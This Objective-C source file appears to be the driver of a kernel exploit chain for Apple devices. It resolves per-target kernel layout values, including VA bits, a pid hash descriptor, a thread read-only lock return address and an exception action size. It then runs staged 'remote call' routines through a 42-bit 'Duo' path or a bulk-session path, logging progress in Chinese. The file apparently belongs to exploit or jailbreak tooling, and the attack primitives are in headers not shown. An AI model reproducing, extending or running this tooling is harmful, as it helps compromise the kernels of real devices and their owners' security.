#import <Foundation/Foundation.h>
#import "remotecall.h"
#import "rc_compat.h"
#import "demo_target.h"
#import "bulk_session_lease.h"
#import "duo_milestone.h"
#import "duo_worker_io.h"

static int qz_duo_run(void) {
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    RCDuoWorkerIO io;
    memset(&io, 0, sizeof(io));
    io.fd = -1;
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && tx_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached) {
        passed = tx_duo_remote_call(^(NSInteger stage) {
            printf("[rcx] stage=%ld\n", (long)stage);
            fflush(stdout);
        }, ^(NSString *line) {
            printf("[rcx] %s\n", line.UTF8String);
            fflush(stdout);
        }, &error);
    }
    if (attached) tx_duo_detach_worker_io();
    if (io.fd >= 0 && !tx_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        printf("[rcx] duo 失败: %s\n", error ? error.localizedDescription.UTF8String : "?");
        fflush(stdout);
    }
    return passed ? 0 : -12;
}

int qz_term_overlay_run(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[rcx] 布局解析失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    printf("[rcx] 布局 OK: target=%lu va_bits=%u pid_hash=0x%llx lockRet=0x%llx spill=%d excAction=%u\n",
           (unsigned long)L->target, L->kernel_va_bits,
           (unsigned long long)L->pid_hash_descriptor,
           (unsigned long long)L->tro_lock_return,
           L->tro_spill_from_fp, L->exception_action_size);
    fflush(stdout);
    if (L->target == RCDemoTargetDuo) {
        printf("[rcx] 走 Duo(42-bit) 路线\n");
        fflush(stdout);
        return qz_duo_run();
    }
    if (!rc_compat_init()) { printf("[rcx] rc_compat_init 失败\n"); fflush(stdout); return -10; }
    if (!RCBulkSessionBegin(&e)) {
        printf("[rcx] bulk session begin 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -11;
    }
    int st = rc_run(^(NSInteger stage) {
        printf("[rcx] stage=%ld\n", (long)stage);
        fflush(stdout);
    });
    RCBulkSessionEnd(&e);
    printf("[rcx] rc_run 返回 %d\n", st);
    fflush(stdout);
    return st;
}
